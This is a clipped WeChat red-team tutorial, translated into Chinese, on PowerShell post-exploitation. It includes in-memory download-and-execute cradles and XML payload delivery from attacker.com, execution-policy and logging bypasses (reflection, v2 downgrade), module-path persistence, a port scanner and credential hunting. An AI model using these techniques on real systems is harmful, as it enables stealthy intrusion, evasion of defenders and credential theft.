---
title: 【微信】利用PowerShell进行后渗透：一份技术入门
source: https://mp.weixin.qq.com/s?__biz=Mzk2NDg3NTc1Mg==&mid=2247486039&idx=1&sn=8994179e20b4752f1277e5f9f8df7c0b&chksm=c5f6b107c3820cf9769cec1d6df548a9e08b24398d110898d5fef1739ad84a6858774b74ffc3
source_host: mp.weixin.qq.com
clip_date: 2026-12-09T01:32:27+08:00
trace_id: e270d7c9-d205-476d-876b-7a7e87440ea0
content_hash: ab6c66f395c2018348c55608e9da84fb09f491f59ce714a2580c78fe6c1c887d
status: synced
tags:
  - 微信
series: null
feed_source: 公众号·红队工坊（weread）
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43075244-d011-81ea-b73b-d6c525d99fbb
ioc: null
---

> 原文标题： PowerShell for Offensive Operations: A Technical Primer

## 引言

PowerShell 不只是系统管理员的脚本语言，它还是 Windows 环境中可用的、最多才多艺的进攻性工具之一。自 Windows 7 与 Server 2008 R2 将其集成以来，PowerShell 就为操作系统的几乎每一个角落——包括 Active Directory 环境——提供了前所未有的访问能力。由于它是系统原生组件，在大多数组织里，它的执行既不会被标记为恶意，也不会被严密监控。这正是我们研究它的原因。

有人跟我说过："PowerShell 不过是个花哨的命令提示符。" 这个评价错得离谱，本文会证明这一点。PowerShell 是一个完整的、基于.NET 的脚本环境，可以访问组件对象模型（COM, Component Object Model）、Windows 管理规范（WMI, Windows Management Instrumentation）以及整个.NET 框架。它能直接从内存中下载并执行脚本，隐蔽性极强。它能直接调用 Windows API 和 DLL 函数。它能通过命令行执行系统自带的命令，从而绕过文件白名单机制。而且关键在于，它能在后渗透阶段降低被防御机制检测到的概率。

2016 年，微软将 PowerShell 开源，并让它可以在各种 Linux 发行版、macOS 甚至 Docker 镜像上使用。但本文的重点是 Windows 环境，在那里 PowerShell 依然是原生且受信任的组件。

## PowerShell 到底是什么？

PowerShell 是一个构建在.NET 框架之上的命令行解释器和面向任务的脚本环境。它提供了对 COM 和 WMI 的访问能力，由此衍生出无数用于持久化和信息收集的可能性。大多数时候，我们用的是 `.ps1` 脚本，或者直接调用 cmdlet。

**cmdlet** （读作 "command-let"）是一种遵循"动词-名词"命名约定的预定义函数。你可以创建自己的 cmdlet，并在会话中调用它们。主要版本如下：

| 版本  | 发布时间 |
| :--- | :--- |
| v1.0 | 2006 年 11 月 |
| v2.0 | 2009 年 10 月 |
| v5.0 | 2016 年 2 月 |
| v7.0 | 2020 年 3 月 |

从 5.0 版本开始，微软实现了多种防护机制，包括日志记录和受限语言模式（Constrained Language Mode）。规避技巧我们将在下一篇文章中讨论。现在你只需要明白：这些防护确实存在，而且并不容易绕过。

## PowerShell 命令行

先熟悉命令行接口。它提供了对 cmdlet、模块、函数和资源的原生访问，同时允许你以交互方式创建任务、函数和变量。

首先，确认进程架构：

```
[Environment]::Is64BitProcess
```

64 位返回 `True` ，32 位返回 `False` 。这很重要，因为 64 位系统上运行 32 位 PowerShell 可以绕过某些安全控制，并访问不同的注册表配置单元。具体来说，就是 `Wow6432Node` 注册表重定向，那里往往存着遗留配置和更弱的安全设置。

如果你在已有的 PowerShell 终端里输入 `powershell` ，你只是在这个终端里又启动了一个实例。如果你需要查看手册：

```
powershell /?
```

这会显示帮助信息——相当于 Linux 上的 `man` 。

### 真正重要的特性

PowerShell 允许缩写参数和参数值，只要缩写无歧义且唯一即可。解析不区分大小写：

```
powershell -executionpolicy bypass .\anyscript.ps1
powershell -ep bypass .\anyscript.ps1
powershell -ex bypass .\anyscript.ps1
```

这三条完全等价。再看几个例子：

```
powershell.exe -ep Bypass
powershell.exe -ex by
```

```
powershell.exe -W h          # WindowStyle Hidden
powershell.exe -Wi hi
```

```
powershell.exe -enco         # EncodedCommand
powershell.exe -ec
```

`-WindowStyle Hidden` 这个标志特别有价值，因为它能让控制台窗口不出现在用户桌面上，从而在交互式操作中降低被肉眼发现的风险。再配合 `-NoProfile` 和 `-NonInteractive` ，你就能得到一个静默的执行环境：

```
powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File .\payload.ps1
```

TAB 补全对命令、参数、文件系统路径和注册表键都有效。但命令的开头必须拼写正确：

```
Get-H<tab>
```

## Get-Command：你的侦察起点

`Get-Command` 会列出所有可用的 cmdlet、函数、应用程序和别名。你可以按字符串、动词或名词来过滤：

```sql
Get-Command
Get-Command get*
Get-Command set*
Get-Command *-acl*
Get-Command *Host
Get-Command *t-Ho*
```

需要熟悉的常见动词： `Get-` 、 `Set-` 、 `New-` 、 `Invoke-` 、 `Find-` 、 `Read-` 。

`Get-Command` 真正的威力在于它的过滤能力。当你刚拿下一台目标机器，需要弄清楚系统能做什么时，你要做的就是把攻击面枚举出来：

```
Get-Command -CommandType Cmdlet | Measure-Object
Get-Command -Module Microsoft.PowerShell.Management
Get-Command -ParameterName ComputerName
```

最后那条尤其有用：它会找出所有接受 `-ComputerName` 参数的 cmdlet，等于给你一份具备远程执行能力的命令清单。这是在语言层面做侦察。

例如，枚举所有与 "Process" 相关的 cmdlet：

```
Get-Command -Noun Process
```

输出：

```
CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Debug-Process                                      3.1.0.0    Microsoft.PowerShell.Management
Cmdlet          Get-Process                                        3.1.0.0    Microsoft.PowerShell.Management
Cmdlet          Start-Process                                      3.1.0.0    Microsoft.PowerShell.Management
Cmdlet          Stop-Process                                       3.1.0.0    Microsoft.PowerShell.Management
Cmdlet          Wait-Process                                       3.1.0.0    Microsoft.PowerShell.Management
```

用代码数一数：

```
(Get-Command -Noun Process).Count
# 5
```

或者数一数所有动词为 "Set" 的 cmdlet：

```
(Get-Command -Verb Set).Count
# 252
```

没错，252 个。有人居然跟我说 PowerShell"功能有限"。这话你们自己品品。

## 别名：通往 Unix 的桥梁

微软特意加入了模仿 Unix/Linux 命令的别名，这让来自那个世界的我们更喜欢 PowerShell 了：

```powershell
Get-ChildItem  = ls, dir, gci
Copy-Item      = cp, copy, cpi
Get-Content    = cat, type, gc
Get-Help       = man, help
Get-Process    = ps, gps
```

枚举所有别名：

```
Get-Alias
```

别名的意义不只是方便——它本身就是一种操作安全手段。命令行里写 `ls` 而不是 `Get-ChildItem` ，可能就能躲过那些针对可疑 PowerShell cmdlet 做的朴素字符串检测规则。这是一种原始形式的混淆，但对付调校不佳的特征规则确实有效。

## Get-Help：文档就是你的朋友

PowerShell 的文档极其完善。 `Get-Help` 相当于 `man` ：

```powershell
Get-Help Get-Help
Get-Help Get-Help -Examples
Get-Help Get-Help -Online
Get-Help Get-Help -Detailed
Get-Help Get-Help -Full
```

你也可以对任何 cmdlet 使用 `-?`：

```
Get-Process -?
```

当你需要查看某个对象的方法和属性时：

```sql
Get-Member
Get-Process | Get-Member -MemberType Method
```

`Get-Member` 在实战中不可或缺。当你把一个对象管道传给它，就能准确知道有哪些方法和属性可用——这些方法你可以直接调用来干进攻的事。比如发现 `Process` 对象有个 `Kill()` 方法，就意味着你可以用代码直接终止进程，而不必依赖可能被监控的 `Stop-Process` 。

## 管道：PowerShell 的闪光之处

管道传递的不是文本，而是对象。这一点与 Unix 管道有本质区别，也正是 PowerShell 强大的根源。管道中的每个 cmdlet 收到的是完整的.NET 对象，属性和方法都在，而不是一段需要解析的字节流。

```powershell
ls | Format-List -Property FullName, Length
ls | Format-List -Property Name, ID, StartTime
ls | Format-List -Property *
```

对数组做数学运算：

```
100, 200, 500 | % {$_ * 50}
```

按名称终止进程：

```
ps -name Chrome | % {Stop-Process $_}
```

按属性过滤：

```powershell
ps | Where-Object {$_.PriorityClass -eq "Normal"}
ps | ? -Property PriorityClass -eq -Value "Normal"
Get-Service | ? {$_.Status -eq "Running"}
```

选取特定属性：

```
Get-Service dhcp | Select ServiceName, CanPauseAndContinue, DisplayName
ps Explorer | Select-Object -Prop ProcessName -ExpandProp Modules | fl
```

`-ExpandProperty` 参数值得特别关注。当你对一个进程执行 `Select-Object -ExpandProperty Modules` ，你并不是在"选一列"，而是在把真正的 `Modules` 集合提取出来并摊平进管道。这样你就能枚举某个进程加载的所有 DLL，这对识别安全产品、被注入的库或者有价值的攻击面非常有用：

```
Get-Process lsass | Select-Object -ExpandProperty Modules | Select-Object ModuleName, FileName
```

排序并取出内存占用最大的几个：

```
ps | Sort-Object -Property WS | Select-Object -Last 5
```

去重：

```sql
"a","b","c","d","a","d","e","e" | Select-Object -Unique
```

跳过文件中的若干行：

```
Get-Content archive.txt | Select-Object -Skip 1
```

搜索模式：

```
Select-String -Path c:\users\user\Documents\*.txt -Pattern pass*
ls -r C:\users\user\Documents -File *.txt | %{ sls -Path $_ -Pattern pass* }
```

`Select-String` （别名 `sls` ）相当于 PowerShell 世界的 `grep` ，但它返回的是 `MatchInfo` 对象，带有 `LineNumber` 、 `Filename` 、 `Matches` 等丰富属性。在后渗透阶段，递归搜索文本文件里的凭据是常见目标，这条管道可以高效完成。

## 模块：复用与抽象

模块是一组相关功能的集合，通常打包成一个文件（一般是 `.psm1` ）或一个目录。模块可以包含脚本、二进制模块、清单文件，或者通过 `New-Module` 创建的动态模块。它们的主要目的是复用和抽象重复任务，遵循面向对象原则。

枚举已导入和可用的模块：

```
Get-Module
Get-Module -ListAvailable
```

导入模块：

```
Import-Module C:\users\user\Documents\script.psm1
```

或者使用 **点源执行（dot-sourcing）**，它会把所有模块、函数和 cmdlet 加载进当前会话：

```
. C:\users\user\Documents\anyscript.ps1
```

`Import-Module` 和点源执行之间的区别很微妙但很重要。 `Import-Module` 会创建一个新的模块作用域——模块里定义的函数和变量是隔离的，除非显式导出。点源执行则在当前作用域里运行脚本，意味着每个函数和变量都会立刻在你的会话中可用。对于那些依赖共享状态、或需要修改调用者环境的进攻脚本，点源执行往往才是正确选择。

查看模块路径环境变量：

```
$Env:PSModulePath
```

放进这些路径的任何脚本都会被 PowerShell 自动加载，并能原生执行。要让一个模块持久化，就在这些路径之一里创建以模块名命名的目录，把模块文件放进去，然后导入它。这本身就是一种持久化技术：把一个恶意模块写进受信任的 `PSModulePath` 目录，你就能确保它在未来的会话中自动加载，连显式的导入命令都不需要。

列出某个特定模块的命令：

```
Get-Command -Module ModuleName
```

市面上有不少现成的进攻性模块，你可以自行尝试。

## New-Object：创建.NET 和 COM 对象

对象是包含方法、属性和特性的类。PowerShell 允许你实例化.NET 类以及 COM 对象（通过 ProgID），这极大地扩展了你的能力边界。

看看 `System.Net.WebClient` ：

```powershell
$webclient = New-Object System.Net.WebClient
$payload    = "https://attacker.com/pl.exe"
$path    = "C:\ProgramData\wmlc.exe"
$webclient.DownloadFile($payload, $path)
```

逐行拆解：

```
$webclient = New-Object System.Net.WebClient
```

把一个 WebClient 对象实例化到变量里。

```
$payload = "https://attacker.com/pl.exe"
```

存下要下载的文件 URL。

```
$path = "C:\ProgramData\wmlc.exe"
```

存下落地路径。 `C:\ProgramData` 通常普通用户可写，而且往往被排除在杀毒软件的实时扫描之外——这个细节值得记住。

```
$webclient.DownloadFile($payload, $path)
```

执行下载。

这就是 **就地取材（Living off the Land）**——利用系统自带资源来规避杀毒软件、EDR 和应用白名单。\[LOLBAS 项目\] https://lolbas-project.github.io/ 就是这类二进制文件（ `certutil` 、 `bitsadmin` 等）的绝佳合集。

但 `New-Object` 不只限于 `WebClient` 。你可以实例化 `System.Diagnostics.Process` ，以细粒度控制窗口样式和凭据来拉起进程：

```powershell
$proc = New-Object System.Diagnostics.Process
$proc.StartInfo.FileName = "cmd.exe"
$proc.StartInfo.Arguments = "/c whoami"
$proc.StartInfo.WindowStyle = "Hidden"
$proc.StartInfo.CreateNoWindow = $true
$proc.Start()
```

这样完全绕开了 `Start-Process` ，而后者可能被 EDR 监控。 `CreateNoWindow` 属性配合 `WindowStyle Hidden` ，能确保进程静默运行。你还可以设置 `StartInfo.UserName` 和 `StartInfo.Password` 以其他用户身份执行——前提是你有凭据——而完全不用调用 `runas.exe` 。

## 无文件攻击

无文件攻击（fileless attack）不写磁盘、几乎不留痕迹，还能规避杀毒软件和 EDR 的检测。我们靠的是反射和内存。

在 PowerShell 中下载并执行代码主要有两种方式：

1\. 把代码（可执行文件或脚本）下载到磁盘，然后执行。

2\. 直接下载并在内存中执行，就在 PowerShell 进程内部，从不接触磁盘。这就是无文件攻击，取证识别难度极高。

只要可能，就应该选第二种。磁盘痕迹是调查人员最主要的取证依据。当一个东西从未接触磁盘时，事件响应人员就只能依赖内存取证和网络日志——而这两者在大多数组织里都很少被收集和分析。

### Invoke-Expression

`Invoke-Expression` （别名 `iex` ）会把字符串当作命令来求值并执行：

```
Invoke-Expression -Command "command"
```

没错，它是一条"执行另一条命令"的命令。更准确地说，它会把用户传入的字符串求值后当作命令执行。如果你直接在终端里输入同样的字符串，它只会被原样回显。

```
Invoke-Expression -Command (Get-Content .\anything.txt)
```

`-Command` 参数接受一个字符串。这意味着你可以动态构造这个字符串——拼接片段、Base64 解码，或者从远程源拉取。然后 `iex` 就会把结果当作在你提示符下输入的命令一样执行。几乎所有 PowerShell 无文件技术都建立在这个基础之上。

看一个实际例子：从远程 URL 读取脚本并执行，全程不落盘：

```
$response = Invoke-WebRequest -Uri "https://attacker.com/task.ps1" -UseBasicParsing
Invoke-Expression $response.Content
```

`Invoke-WebRequest` 返回一个对象，它的 `Content` 属性以字符串形式保存了原始响应体。随后 `Invoke-Expression` 执行它。脚本从头到尾都没有接触过文件系统。

### Net.WebClient.DownloadString

这个方法会把请求的资源下载为字符串：

```
(New-Object Net.WebClient).DownloadString("http://host/file")
```

把下载方法和执行 cmdlet 组合起来：

```
iex (New-Object Net.WebClient).DownloadString("http://attacker/payload")
```

从 `cmd.exe` 里调用时，用单引号代替双引号：

```
powershell iex (New-Object Net.WebClient).DownloadString('http://attacker/payload')
```

或者用变量：

```powershell
$downloader = New-Object System.Net.WebClient
$payload    = "https://attacker.com/anyscript.ps1"
$command    = $downloader.DownloadString($payload)
Invoke-Expression $command
```

这样就把 `anyscript.ps1` 直接下载到内存中执行了。

为什么用 `DownloadString` 而不是 `DownloadFile` ？因为 `DownloadString` 把内容作为.NET `String` 对象返回在内存里，而 `DownloadFile` 会写入磁盘。前者无文件，后者不是。当你把 `DownloadString` 和 `Invoke-Expression` 组合使用，整条攻击链——从网络请求到代码执行——都发生在 PowerShell 进程的内存空间里。不创建文件，不修改注册表键，也不会产生任何记录脚本内容的事件日志条目。

### System.Xml.XmlDocument

`System.Xml.XmlDocument` 类可以把文件或文本读入 XML 文档对象。你可以执行文档里给出的命令，而这类文档在互联网流量中很常见。配合 HTTPS 请求，这是规避安全机制的绝佳方式，因为 XML 是一种无处不在的数据格式，极少引起怀疑。

这门技术的做法是：把载荷组织成一个 XML 文档，让特定节点里存放要执行的命令。因为命令埋在 XML 结构内部，那些简单的字符串匹配检测规则——只会在行首找 `Invoke-Expression` 或 `IEX` 这类模式——就不会触发。XML 解析器提取出内容，然后你显式执行它。

首先，按想要的结构创建一个 XML 文件。注意节点名是随意取的——任何合法的 XML 元素名都行：

```html
<?xml version="1.0"?>
<configuration>
  <settings>
    <task id="1">Set-ExecutionPolicy Bypass -Force -Scope Process</task>
    <task id="2">$env:COMPUTERNAME; whoami /priv</task>
    <task id="3">Get-ChildItem C:\Users -Directory | Select-Object Name</task>
  </settings>
</configuration>
```

然后实例化该类，加载文档，执行各个节点：

```powershell
$xml = New-Object System.Xml.XmlDocument
$xml.Load("https://attacker.com/config.xml")
$xml.configuration.settings.task | ForEach-Object { Invoke-Expression $_.InnerText }
```

`InnerText` 属性提取每个 `<task>` 元素的文本内容。把这个集合管道传给 `ForEach-Object` ，并对每个 `InnerText` 调用 `Invoke-Expression` ，就能依次执行每条命令。这比硬编码节点路径更优雅，也更容易扩展——需要多少条 `<task>` 就加多少条。

另一种做法是使用 XPath 查询，适用于更复杂的文档结构：

```powershell
$xml = New-Object System.Xml.XmlDocument
$xml.Load("https://attacker.com/config.xml")
$xml.SelectNodes("//task") | ForEach-Object { Invoke-Expression $_.'#text' }
```

`SelectNodes` 配合 XPath 表达式（ `//task` 会选中任意深度的所有 `<task>` 元素）返回一个 `XmlNodeList` 。遍历它并访问 `#text` 属性即可得到内部文本。当 XML 结构很深或结构不固定时，这种做法更稳健。

这里的运营优势相当显著。网络防御方检查 HTTPS 流量时，看到的只是对某个 XML 文件的请求——这在企业环境中完全是正常现象。响应也是合法的 XML。网络流量里没有任何一处"看起来像恶意"。只有当 PowerShell 进程解析 XML 并提取出 `<task>` 内容时，载荷才暴露自己——而那时，执行早就完成了。

## 绕过执行策略

ExecutionPolicy 不是安全边界——它是一个防止意外执行脚本的安全特性，而不是用来阻挡决心坚定的攻击者。微软自己就反复强调过这一点。尽管如此，理解绕过技巧仍然必不可少。

最直接的方法：

```
powershell -ExecutionPolicy Bypass .\anyscript.ps1
```

把内容管道传给 PowerShell 可以完全绕过策略，因为输入会被当作交互式命令处理，而不是脚本文件：

```
Echo 'Write-Host "Policy bypassed"; Get-Host;' | powershell -noprofile -
```

```
Get-Content .\anyscript.ps1 | powershell -noprofile -
```

用脚本块（script block）配合 `Invoke-Command` 也能绕过基于文件的策略强制：

```
Invoke-Command -ScriptBlock {Write-Host "Policy bypassed"; Get-Host}
```

在进程作用域设置策略只影响当前会话：

```
Set-ExecutionPolicy Bypass -Force -Scope Process
```

在用户作用域设置，则对当前用户持久生效：

```
Set-ExecutionPolicy Bypass -Force -Scope CurrentUser
```

而通过反射在内存中绕过，大概是最优雅的一种，因为它根本不修改任何策略：

```php
($bpexec = $executioncontext.gettype().getfield("_context","nonpublic,instance").getvalue($executioncontext)).gettype().getfield("_authorizationManager","nonpublic,instance").setvalue($bpexec, (new-object System.Management.Automation.AuthorizationManager "Microsoft.PowerShell"))
```

这门反射技术访问 `ExecutionContext` 对象的内部 `_context` 字段，取出 `_authorizationManager` 字段，并将其替换为一个无条件允许执行的新 `AuthorizationManager` 实例。不修改注册表键，不改变任何策略，只是在当前进程的运行时里，把授权检查直接架空了。

编码命令提供了另一层混淆。 `-EncodedCommand` 参数接受一个 Base64 编码的 UTF-16LE 字符串：

```
$encCmd = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("Get-Host"))
powershell -EncodedCommand $encCmd
```

编码有两个作用：既能规避记录原始参数的命令行日志，又能避免在多层 shell 之间传递复杂命令时的引号问题。注意，.NET 里的 `[System.Text.Encoding]::Unicode` 就是 UTF-16LE，这正是 `-EncodedCommand` 所期望的编码。用 `UTF8` 生成的字符串 PowerShell 无法解码。

针对特定版本执行时，可以降级到 PowerShell v2，它缺少后来版本引入的许多日志和安全特性：

```
powershell -Version 2
$PSVersionTable
```

如果系统装还着 PowerShell v2——很多遗留系统确实还装着——降级到它就会禁用脚本块日志、转录和 AMSI 集成。这是一种简单到可怕的规避手法，它完全依赖目标系统没有移除这个过时组件。

## 实战应用：超越基础

让我们跳出孤立命令，看看这些原语如何组合成可用的操作技术。

### 进程发现与内存分析

取工作集内存占用第四大的进程：

```
Get-Process | Sort-Object WorkingSet -Descending | Select-Object -Index 3
```

输出：

```
Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
   2888     111   331272     239264     717,80  19000   1 chrome
```

`Select-Object -Index 3` 取出的是第四个元素（索引从零开始）。这对初筛很有用：弄清哪些进程占内存最多，往往能发现浏览器、办公软件，或者——有时候——你需要注意的安全工具。

### 用 TcpClient 做网络侦察

我遇到过不止一次这样的场景：在红队行动中你拿下一台 Windows 主机，环境严密封锁。没有 Nmap，没有 netcat，也没有能落地而不触发 EDR 的编译二进制文件。也许主机的出站过滤很严，也许你根本不能冒险从互联网拉工具。这种情况下，你不会坐等扫描器自己出现，你得用手头的、操作系统已经给你的东西手动扫。这就是红队成员和"只会跑工具的人"的区别。

PowerShell 内置了对整个.NET 框架的访问，而.NET 框架提供了 `System.Net.Sockets.TcpClient` ——一个专门用于 TCP 连接的类。我们可以滥用它，完全在内存中构建一个可用的端口扫描器，没有外部依赖，也没有磁盘痕迹。你和网络侦察之间，只隔着几行 PowerShell。

下面是一个使用 `Net.Sockets.TcpClient` 的基础端口扫描器：

```powershell
$target = "127.0.0.1"
1..1024 | ForEach-Object {
    $client = New-Object Net.Sockets.TcpClient
    try {
        $async = $client.BeginConnect($target, $_)
        if ($async.AsyncWaitHandle.WaitOne(100, $false) -and $client.Connected) {
            Write-Host "[+] Port $_ open" -ForegroundColor Green
        }
    } catch {
        # Connection refused or timed out
    } finally {
        $client.Close()
    }
}
```

这里用的是带 100 毫秒超时的异步连接尝试。 `BeginConnect` 发起连接而不阻塞， `AsyncWaitHandle.WaitOne` 带超时地等待完成。如果连接成功且 `Connected` 为 `True` ，端口就是开放的。 `finally` 块保证无论结果如何都关闭套接字，避免大范围扫描时句柄泄漏。

用 `ConnectAsync` 更高效的版本：

```powershell
$target = "127.0.0.1"
1..1024 | ForEach-Object {
    $client = New-Object Net.Sockets.TcpClient
    try {
        if ($client.ConnectAsync($target, $_).Wait(100) -and $client.Connected) {
            Write-Host "[+] Port $_ open" -ForegroundColor Green
        }
    } catch {} finally { $client.Close() }
}
```

`ConnectAsync` 返回一个 `Task` 对象，`.Wait(100)` 最多阻塞 100 毫秒。这比 `BeginConnect` / `AsyncWaitHandle` 模式更简洁，但功能等价。两种做法都避开了默认 TCP 超时——那可能长达 20 秒甚至更久，扫 1024 个端口时完全不能接受。

### 远程脚本执行

从远程源下载并执行脚本：

```powershell
$url = "https://raw.githubusercontent.com/anyuser/repo/main/anyscript.ps1"
$wc = New-Object System.Net.WebClient
Invoke-Expression $wc.DownloadString($url)
```

成功了吗？如果没成功，检查一下执行策略、网络限制，或者脚本是否需要参数。如果目标启用了 AMSI，而脚本又含有已知恶意特征，下载可能成功但执行会被拦截。这时候就轮到下一篇文章里的规避技术出场了。

### 文件中的凭据搜寻

递归搜索类似密码的字符串：

```
Get-ChildItem -Path C:\Users -Recurse -Include *.txt,*.xml,*.config,*.ini -ErrorAction SilentlyContinue |
    Select-String -Pattern "password|passwd|pwd|secret|token" -ErrorAction SilentlyContinue |
    Select-Object Path, LineNumber, Line
```

`-ErrorAction SilentlyContinue` 会压制"拒绝访问"错误——否则遍历当前用户无权读取的目录时，这些错误会把输出刷爆。 `Select-String` 返回带 `Path` 、 `LineNumber` 、 `Line` 属性的 `MatchInfo` 对象，给你精确的定位以便进一步调查。这是最基础的凭据搜寻技术——简单、有效，而且完全是 PowerShell 原生的。

## 结语

PowerShell 是一个可怕的进攻性工具。它的原生存在、与.NET、COM 和 WMI 的深度集成，以及完全在内存中执行的能力，使它成为后渗透阶段不可或缺的利器。本文涵盖的技术——管道操纵、模块导入、对象实例化、无文件下载与执行、基于 XML 的载荷投递，以及执行策略绕过——构成了 PowerShell 战术技巧的基础。

如果以后有人跟你说 PowerShell"不过是个命令提示符"，你现在有 252 个理由去反驳他。

下一篇文章，我们将深入 **PowerShell 的规避技术**，涵盖用户代理伪造以混入正常浏览器流量、能穿越企业基础设施而不引起警报的代理感知下载、用 Invoke-Obfuscation 等工具做混淆，以及更多内容。敬请期待。

**如果你对网络安全、红队攻防技术充满热情，渴望学习更多实战技巧，例如渗透测试、自动化脚本编写、免杀技术等， 欢迎关注我的公众号**

**

在这里，我会持续分享更多高质量的技术文章，与你一同探索网络安全的奥秘，提升实战技能！ 让我们一起在队攻防的道路上，不断精进，突破边界！**
